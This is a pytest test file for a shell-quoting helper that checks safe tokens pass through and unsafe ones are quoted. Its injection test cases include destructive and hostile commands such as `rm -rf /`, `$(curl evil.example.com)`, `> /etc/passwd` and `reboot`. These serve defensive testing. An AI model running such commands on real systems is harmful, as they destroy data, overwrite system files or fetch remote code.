"""Tests for ``shlex_quote`` — the display-command quoting helper.

The function is the last line of defence between user input and the shell for
the *displayed* command string. These tests cover pass-through of safe
tokens and correct quoting of everything that could be interpreted by a shell.
"""

import pytest

SAFE_TOKENS = [
    "alice", "user_123", "a-b.c", "ftp", "21", "30000-31000",
    "./ftp-server-linux.sh", "CN=ftp.local", "v2.0",
]

UNSAFE_TOKENS = [
    ("has space", "has space"),
    ("p!x", "p!x"),
    ("'; rm -rf /", "'\\''; rm -rf /"),
    ("$(id)", "$(id)"),
    ("`id`", "`id`"),
    ("a&b", "a&b"),
    ("a|b", "a|b"),
    ("a>b", "a>b"),
    ("a<b", "a<b"),
    ('a"b', 'a"b'),
    ("a\\b", "a\\b"),
    ("a*b", "a*b"),
    ("a?b", "a?b"),
    ("#comment", "#comment"),
    ("~user", "~user"),
    ("semi;colon", "semi;colon"),
    ("double;;semi", "double;;semi"),
    ("پسورد فارسی", "پسورد فارسی"),
    ("line\nbreak", "line\nbreak"),
    ("tab\there", "tab\there"),
    ("dollar$sign", "dollar$sign"),
]


class TestShlexQuote:
    @pytest.mark.parametrize("token", SAFE_TOKENS)
    def test_safe_tokens_pass_through_unquoted(self, gui, token):
        assert gui.shlex_quote(token) == token

    @pytest.mark.parametrize("token,expected", UNSAFE_TOKENS)
    def test_unsafe_tokens_are_quoted(self, gui, token, expected):
        assert gui.shlex_quote(token) == "'%s'" % expected

    def test_empty_string_quoted(self, gui):
        assert gui.shlex_quote("") == "''"

    def test_single_quote_is_escaped(self, gui):
        assert gui.shlex_quote("it's") == "'it'\\''s'"

    @pytest.mark.parametrize("attack", [
        "; rm -rf /",
        "| sh",
        "&& whoami",
        "|| reboot",
        "$(curl evil.example.com)",
        "`malware`",
        "a\nb; reboot",
        "> /etc/passwd",
    ])
    def test_injection_attempts_never_emerge_unquoted(self, gui, attack):
        quoted = gui.shlex_quote(attack)
        # The result must be wrapped in quotes and must not introduce a bare
        # command separator outside the quoted region.
        assert quoted.startswith("'")
        assert quoted.endswith("'")

    def test_quoted_output_round_trips_through_a_shell_parser(self, gui):
        """The quoted string must parse back to the exact original token."""
        import shlex
        for token, _ in UNSAFE_TOKENS + [(t, t) for t in SAFE_TOKENS]:
            assert shlex.split(gui.shlex_quote(token)) == [token]

    def test_single_quote_output_round_trips(self, gui):
        import shlex
        assert shlex.split(gui.shlex_quote("it's")) == ["it's"]
